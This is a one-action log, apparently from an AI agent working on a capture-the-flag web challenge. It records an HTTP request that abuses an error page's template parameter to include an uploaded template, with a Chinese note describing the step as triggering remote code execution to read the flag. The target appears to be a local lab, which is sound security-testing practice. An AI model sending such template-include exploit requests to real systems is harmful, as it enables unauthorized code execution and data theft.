# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 触发get_flashed_messages RCE模板include验证flag读取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含flag则完成；若500则停止RCE盲试转向/loan_details端点或纯文件读取语法","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type=images/rce_flash.html\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"触发get_flashed_messages RCE模板include验证flag读取","identifier":"trigger_flash_rce_include"}
```

